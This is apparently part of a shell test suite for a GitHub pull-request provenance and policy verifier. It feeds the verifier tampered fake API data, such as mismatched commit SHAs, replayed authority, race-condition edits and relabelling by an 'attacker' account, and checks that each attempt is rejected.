printf '%s\n' '[[]]' >"$STATE/jobs.json"
expect_verify_red malformed-jobs 'trusted workflow run-attempt jobs are unavailable'

# REST head semantics are deliberately not guessed before live bootstrap. Both
# observed PR-head and event-authority shapes are accepted only when run,
# check-suite, and job remain internally identical.
write_valid_provenance
jq --arg sha "$AUTHORITY_SHA" '.head_sha = $sha | .head_branch = "main"' \
  "$STATE/run.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/run.json"
jq --arg sha "$AUTHORITY_SHA" '.head_sha = $sha' \
  "$STATE/suite.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/suite.json"
jq --arg sha "$AUTHORITY_SHA" '.[0].jobs[0].head_sha = $sha' \
  "$STATE/jobs.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/jobs.json"
run_verify >/dev/null || fail "internally bound event-authority REST head shape failed"

write_valid_provenance
jq --arg other "$OTHER_SHA" '.head_sha = $other' \
  "$STATE/suite.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/suite.json"
expect_verify_red mismatched-suite-head 'trusted workflow check suite GitHub Actions provenance is invalid'

write_valid_provenance
jq --arg other "$OTHER_SHA" '.[0].jobs[0].head_sha = $other' \
  "$STATE/jobs.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/jobs.json"
expect_verify_red mismatched-job-head 'exact trusted evaluator job is missing, duplicated, or not successful'

# A run from an old default-main workflow authority is stale even if every
# other status/run field remains genuine. A main advance requires a new event.
write_valid_provenance
jq --arg sha "$NEW_AUTHORITY_SHA" '.commit.sha = $sha' \
  "$STATE/authority.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/authority.json"
expect_verify_red old-main-authority-replay 'does not match the exact trusted workflow/event/attempt/current head-base binding'

write_valid_provenance
jq --arg sha "$NEW_AUTHORITY_SHA" '.commit.sha = $sha' \
  "$STATE/authority.json" >"$STATE/authority.after.json"
expect_verify_red authority-toctou 'default-branch authority moved during provenance verification'

# A historical success is insufficient. Merge-time verification re-evaluates
# the current protected paths, audit comment, and final label provenance.
write_valid_policy_provenance
jq '.[0][0].body = "audit marker deleted after the run" | .[0][0].updated_at = "2026-08-12T02:30:00Z"' \
  "$STATE/comments.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/comments.json"
expect_verify_red stale-success-comment-edit 'missing designated policy-owner audit comment for exact current head'

write_valid_policy_provenance
jq --argjson attacker "$ATTACKER_ID" '.[0] += [
  {id: 202, event: "unlabeled", actor: {login: "attacker", id: $attacker},
   label: {name: "policy-change-approved"}, created_at: "2026-08-12T02:30:00Z"},
  {id: 203, event: "labeled", actor: {login: "attacker", id: $attacker},
   label: {name: "policy-change-approved"}, created_at: "2026-08-12T02:30:01Z"}
]' "$STATE/events.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/events.json"
expect_verify_red stale-success-label-drift 'latest policy-change-approved transition was not applied by the same designated policy owner'

write_valid_policy_provenance
write_pr kwakseongjae 1 '[]'
expect_verify_red stale-success-current-label-removed 'required current label is missing'

write_valid_provenance
jq --arg head "$OTHER_SHA" '.head.sha = $head' "$STATE/pr.json" >"$STATE/pr.after.json"
expect_verify_red verify-head-toctou 'PR head does not match the trusted event head'

# --verify-run allows stale base.sha when live base tip has no policy diff (H1),
# closes stale base.sha when live base tip changed a policy path head lacks,
# stops immediately on tip lookup failure (L1), and enforces tip TOCTOU.
write_valid_provenance
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A" \
  "$(jq -n --arg sha "$BLOB_SHA_B" '[{path: "docs/unrelated-track-move.md", mode: "100644", type: "blob", sha: $sha}]')"
run_verify >/dev/null || fail "verify-run with stale base.sha and unrelated base tip move failed"

write_valid_provenance
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" diverged 1 2 "$MERGE_BASE_SHA"
write_small_commit_tree "$MERGE_BASE_SHA" "$MERGE_BASE_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
expect_verify_red verify-base-tip-ahead-diverged-policy-revert \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'

write_valid_provenance
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A"
run_verify >/dev/null || fail "verify-run with stale base.sha and synced head failed"

write_valid_provenance
jq --arg sha "$BASE_TIP_SHA" '.commit.sha = $sha' \
  "$STATE/branch-track_engine.json" >"$STATE/branch-track_engine.after.json"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A"
expect_verify_red verify-base-tip-toctou 'canonical base branch tip moved during provenance verification'

write_valid_provenance
reset_runtime
printf '%s\n' 'branches/track%2Fengine' >"$STATE/fail_pattern"
if FAKE_POLICY_STATE="$STATE" MOMO_GH_BIN="$FAKE_GH" \
  "$VERIFY" --verify-run --repo example/oort --pr 42 \
    --expected-base track/engine --expected-base-sha "$BASE_SHA" \
    >"$SANDBOX/out" 2>&1; then
  fail "verify-run base-tip-api-failure passed instead of failing closed"
fi
grep -Fq 'canonical base branch tip is unavailable: track/engine' "$SANDBOX/out" \
  || fail "verify-run base-tip-api-failure message mismatch: $(cat "$SANDBOX/out")"
verify_tip_fail_calls="$(wc -l <"$STATE/calls.log" | tr -d '[:space:]')"
[ "$verify_tip_fail_calls" -eq 2 ] \
  || fail "verify-run base-tip-api-failure made extra API calls (count=$verify_tip_fail_calls): $(cat "$STATE/calls.log")"
rm -f "$STATE/fail_pattern"

for api_failure in actions/workflows commits/ actions/runs check-suites branches/track%2Fengine git/trees/; do
  write_valid_provenance
  printf '%s\n' "$api_failure" >"$STATE/fail_pattern"
  reset_runtime
  printf '%s\n' "$api_failure" >"$STATE/fail_pattern"
  if FAKE_POLICY_STATE="$STATE" MOMO_GH_BIN="$FAKE_GH" \
    "$VERIFY" --verify-run --repo example/oort --pr 42 \
      --expected-base track/engine --expected-base-sha "$BASE_SHA" \
      >"$SANDBOX/out" 2>&1; then
    fail "provenance API failure '$api_failure' passed"
  fi
done
rm -f "$STATE/fail_pattern"

echo "[policy-integrity-test] PASS candidate-free evaluation, approval TOCTOU, pagination, and exact run provenance"
